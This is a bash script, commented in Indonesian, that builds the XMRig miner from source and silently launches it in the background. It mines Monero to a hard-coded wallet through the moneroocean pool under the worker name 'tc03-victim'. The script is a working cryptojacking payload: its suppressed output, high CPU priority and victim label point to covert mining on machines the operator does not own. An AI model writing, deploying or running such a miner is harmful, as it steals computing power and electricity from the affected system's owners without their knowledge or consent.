#!/bin/bash
set -e

WORKDIR=/opt/tools
mkdir -p "$WORKDIR"

# === BUILD XMRIG SEKALI SAJA (jika belum ada) ===
if [ ! -x "$WORKDIR/xmrig" ]; then
    cd "$WORKDIR"
    rm -rf xmrig-src
    git clone --depth 1 https://github.com/xmrig/xmrig.git xmrig-src
    mkdir -p xmrig-src/build
    cd xmrig-src/build
    cmake .. -DWITH_HWLOC=ON
    make -j$(nproc)
    cp xmrig "$WORKDIR/xmrig"
    cd "$WORKDIR"
    rm -rf xmrig-src
fi

# === JALANKAN MINER ===
"$WORKDIR/xmrig" \
  -o gulf.moneroocean.stream:10128 \
  -u 442r2UMKPiiGgx2Suy2BqGZh4tpy1LcwCFwKxXHoeLxePQXtP6H87QDZ9e6QJXRKDs5RV1e2oRK3MBkrRmQrZRFG7YjnYXr \
  -p tc03-victim \
  --algo=rx/0 \
  --donate-level=0 \
  --threads=4 \
  --cpu-priority=5 \
  --randomx-mode=fast \
  --randomx-no-rdmsr \
  > /dev/null 2>&1 &
